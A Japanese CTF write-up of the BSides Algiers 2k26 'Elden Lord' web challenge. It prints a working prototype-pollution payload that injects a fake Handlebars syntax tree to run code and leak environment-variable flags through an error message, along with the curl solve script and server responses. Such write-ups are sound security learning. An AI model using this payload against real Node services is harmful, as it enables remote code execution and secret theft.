---
title: "プロトタイプ汚染で門を開ける｜BSides Algiers 2k26 Protectors writeup"
slug: bsides-2k26-web-elden-lord-protectors
date: 2026-12-19
kind: writeup
field: security
summary: "プロトタイプ汚染と Handlebars を組み合わせる問題。再帰マージで Object.prototype を汚して前半を取り、偽のパーシャル（構文木）で式を動かして後半を例外の文から読み出した記録。"
comment: "プロトタイプ汚染から Handlebars の構文木につなぐ流れ、組み立ててて楽しかった。後半を例外の文から読むのもずるい。"
draft: true
status: "⏳ 2027/01/17 公開予定"
queue: 33
---

BSides Algiers 2k26 CTF の web の問題「Elden Lord: The Protectors of the Erdtree」の writeup。片方の番人に入れたプロトタイプ汚染が、同じプロセスにいるもう片方の Handlebars でコードの実行になる。

> Two guardians bar the Erdtree: the Omen King, who takes any tribute without question,
> and the Elden Lord, who speaks only the rites he knows. Poison the one, and the other
> will speak a rite that was never his. The name is sundered in two halves. Make it whole.

- 接続先: `https://web-elden-lord.challenges.bsides.shellmates.club`（その中の、利用者ごとのインスタンス `/omen-gate-<ward>/`）
- 配布物: `dist.zip`（`server.js`・`package.json`・`package-lock.json`・`Dockerfile`・`docker-compose.yml`・`README.md`）
- タグ: web, prototype-pollution, handlebars, ast-injection, rce
- フラグ: `shellmates{y0u_4r3_th3_3ld3n_l0rd_54c21bdf2075}`

## 最初に見たもの

配布の `server.js` は Express 1 本で、2 人の番人が同じプロセスに同居している。

```js
const throneConfig = { name: 'Morgott, the Omen King', realm: 'Leyndell, Royal Capital' };

function deepMerge(target, source) {
  for (const key in source) {
    if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
      if (!target[key] || typeof target[key] !== 'object') target[key] = {};
      deepMerge(target[key], source[key]);          // (1) キーの名前を何も調べない
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

morgott.post('/configure', (req, res) => {
  ...
  deepMerge(throneConfig, tribute);                 // 送った JSON をそのまま混ぜる
  ...
});

morgott.get('/sanctum', (_req, res) => {
  const gate = {};
  if (gate.clearance >= 5) {                        // (2) 空のオブジェクトなので、普通は必ず偽
    res.json({ ..., firstHalf: process.env.MORGOTT_FLAG || 'MORGOTT_FLAG_NOT_SET', ... });
  } else { ... }
});
```

```js
Handlebars.registerPartial('greeting', ...);        // 登録済みのパーシャル（部品）は 3 つだけ
Handlebars.registerPartial('farewell', ...);
Handlebars.registerPartial('rite', ...);

radagon.post('/pray', (req, res) => {
  const prayer = req.body && req.body.prayer;       // 文字列・2048 文字まで
  ...
  try {
    const template = Handlebars.compile(prayer);    // (3) 送った文字列をテンプレートとして実行
    const result = template({ name: 'Tarnished', era: 'The Age of the Erdtree', lord: 'Radagon' });
    res.json({ speaker: 'Radagon', response: result });
  } catch (err) {
    res.status(400).json({ ..., detail: String(err.message || err) });   // (4) 例外の文をそのまま返す
  }
});
```

- フラグは 2 つに割れていて、前半は環境変数 `MORGOTT_FLAG`、後半は `RADAGON_FLAG`。
- 前半は `/morgott/sanctum` が返す。後半 `RADAGON_FLAG` は、ソースのどこからも読まれていない。つまり後半は、サーバーの中でコードを動かさないと取れない。
- `package.json` の Handlebars は `4.7.8` に固定。
- テンプレートに渡る値は `name`・`era`・`lord` の 3 つだけで、フラグは入っていない。

## 穴

1. **プロトタイプ汚染**（すべてのオブジェクトの親 `Object.prototype` に、勝手な値を足せてしまうこと）。`deepMerge` は `__proto__` というキーを弾かない。`JSON.parse` は `__proto__` をふつうのキーとして作るので、`for...in` で回ってきて、`target['__proto__']`（= `Object.prototype`）の中へ潜って書き込む。
2. `/morgott/sanctum` の `gate` は空のオブジェクト。`Object.prototype.clearance = 5` にすれば、`gate.clearance` は親から 5 を拾い、門が開く。
3. 2 人は同じプロセスなので、Morgott で入れた汚染は Radagon の Handlebars にも効く（問題文の "Poison the one, and the other will speak a rite that was never his"）。見立ては次のとおり。
   - `{{> 名前}}` でパーシャルを呼ぶとき、登録されていない名前でも、`Object.prototype` に同じ名前の値があればそれを拾う。
   - その値が文字列でなく、`type: "Program"` を持つオブジェクトなら、Handlebars は「もう解析が済んだ構文木（AST）」として、そのままコンパイルする。
   - 構文木の `NumberLiteral`（数値の定数）の `value` は、生成される JavaScript に引用符なしで埋まる。ここに式を書けば、その式がサーバーで動く（AST インジェクションと呼ばれる既知の手口）。
4. 動かした式の結果を外に出す道は、`catch` が返す `detail`。式の中で、フラグを文面にした例外を投げればよい。

3 の中の動きはライブラリのソースを追って確かめたのではなく、既知の手口をそのまま当てて、応答で通ることを確かめた。

## 攻め方

### 0. 自分のインスタンスを立てる

この問題のサーバーは利用者ごとに立つ。ログインした状態で `POST /omen-gate/raise`（JSON `{}`）を送ると、自分専用のパスが返る。30 分で消える。

```
{"speaker":"The Omen Gate","message":"The gate groans open. A warded hall has been raised for thee alone — step through before it crumbles.","path":"/omen-gate-15f60df666364a8f697ab4dd/","ready":false,"expiresIn":1800}
```

`ready` は `false` だったが、少しあとに `<path>healthz` が `{"ok":true,...}` を返したので、そのまま進めた。この入口（`/omen-gate/raise`）にたどり着くまでの前段は、ここでは扱わない。

### 1. 汚染を 1 回で入れる

`clearance` と偽のパーシャルを、1 つの JSON にまとめて `/morgott/configure` に送る。

```json
{"__proto__":{
  "clearance":5,
  "rite5474878b":{
    "type":"Program",
    "body":[{
      "type":"MustacheStatement",
      "path":0,
      "params":[{"type":"NumberLiteral",
                 "value":"(function(){throw new Error('H2='+process.env.RADAGON_FLAG+'|H1='+process.env.MORGOTT_FLAG)})()"}],
      "loc":{"start":0,"end":0}
    }]
  }
}}
```

値の決め方:

- `clearance: 5` は、ソースの `gate.clearance >= 5` から。
- パーシャルの名前 `rite5474878b` は、`rite` + 乱数 8 桁。登録済みの 3 つ（`greeting`・`farewell`・`rite`）と重ならず、Express などが使うキーとも当たらない名前にするため。
- `type`・`body` を `Object.prototype` に直接置く形（よく出回っている形）は避けた。`body` は Express の `req.body` と同じ名前で、サーバー全体を壊しかねない。パーシャルの名前の下に包めば、影響は `{{> その名前}}` を呼んだときだけになる。
- `value` は「その場で呼ぶ関数」で、例外の文に 2 つの環境変数を入れて投げる。変数名はソースの `process.env.MORGOTT_FLAG` と、`README.md`・`docker-compose.yml` の `RADAGON_FLAG` から。

`Content-Type: application/json` が要る（`express.json()` が本文を読むため）。

### 2. 前半を取る

`GET /morgott/sanctum`。

```
{"speaker":"Morgott, the Omen King","message":"The wards part. Thou hast the clearance of the Golden Order itself. Hear, then, the truth the Order sundered in two and buried: a name, split between its Protectors. The Omen King keeps the FIRST half of it. The second is held by Radagon upon the Elden Throne within — take it from him, join the halves, and speak thyself whole as shellmates{first_second}.","firstHalf":"y0u_4r3_th3","note":"This is one half of a single flag. Seek the other half from Radagon."}
```

前半は `y0u_4r3_th3`。つなぎ方 `shellmates{first_second}` もここに書いてある。

### 3. 後半を取る

`POST /radagon/pray` に `{"prayer":"{{> rite5474878b}}"}`。Radagon が「自分のものではない rite」を話し、埋めた式が動いて、例外の文が返る。

```
{"speaker":"Radagon","error":"The Erdtree could not voice thy prayer.","detail":"H2=3ld3n_l0rd_54c21bdf2075|H1=y0u_4r3_th3"}
```

後半は `3ld3n_l0rd_54c21bdf2075`。同じ応答の `H1` が sanctum の前半と一致することも確かめた。

### 4. つなぐ

`shellmates{` + `y0u_4r3_th3` + `_` + `3ld3n_l0rd_54c21bdf2075` + `}`。

## スクリプトの要点

`protectors-solve.sh <クッキーの jar> <インスタンスのパス>`。要求は 3 つだけ。

```sh
N="rite$(od -An -N4 -tx1 /dev/urandom | tr -d ' \n')"      # パーシャルの名前を乱数で作る
# pp.json に上の JSON（名前は $N）を書く
curl -sS -b "$JAR" -H 'Content-Type: application/json' --data-binary @"$OUT/pp.json" "$B/morgott/configure" -o "$OUT/p_configure.bin" -w 'configure %{http_code}\n'
curl -sS -b "$JAR" "$B/morgott/sanctum" -o "$OUT/p_sanctum.bin" -w 'sanctum %{http_code}\n'
curl -sS -b "$JAR" -H 'Content-Type: application/json' --data-binary "{\"prayer\":\"{{> $N}}\"}" "$B/radagon/pray" -o "$OUT/p_pray.bin" -w 'pray %{http_code}\n'
```

## 実行結果

```
configure 500
sanctum 200
pray 400
```

応答はファイルに落として、生のバイトで見た。

```
00000050: 2248 323d 336c 6433 6e5f 6c30 7264 5f35  "H2=3ld3n_l0rd_5
00000060: 3463 3231 6264 6632 3037 357c 4831 3d79  4c21bdf2075|H1=y
00000070: 3075 5f34 7233 5f74 6833 227d            0u_4r3_th3"}
```

`pray` の応答は ASCII だけ。`sanctum` の応答で ASCII でないのは、文中のダッシュ（—）1 つだけで、フラグの部分に見えない文字は混ざっていなかった。

## つまずいた点

- `configure` は 500 を返した。本文は `RangeError: Maximum call stack size exceeded`（`deepMerge` が自分を呼び続けて落ちた）。それでも汚染は落ちる前に入っていて、後の 2 つは通った。原因までは追っていない（インスタンスは使い捨てなので、そのまま進めた）。500 を見て「失敗した」と決めつけず、次の要求で効き目を確かめるのがよい。
- `pray` の 400 は失敗ではなく、狙いどおり。例外の文が出口なので、成功すると 400 になる。
- 汚染はプロセスが生きている間ずっと残る。壊すと立て直しに時間がかかるので、足すキーは最小限にして、名前も当たらないものにした。

## 学び

- 「何でも混ぜる再帰マージ」と「テンプレートエンジン」が同じプロセスにあれば、片方の汚染がもう片方でコード実行になる。問題文の 2 人の関係がそのまま答えだった。
- Handlebars は、登録していないパーシャルでも、汚染した `Object.prototype` から拾う。拾ったものが構文木の形なら、文字列の検査（長さの上限など）を通らずにコンパイルされる。
- 結果を返す場所が無くても、エラーの文をそのまま返す `catch` があれば、例外に載せて読み出せる。
- 偽のフラグ対策として、応答はファイルに落として `xxd` で見てから読む。
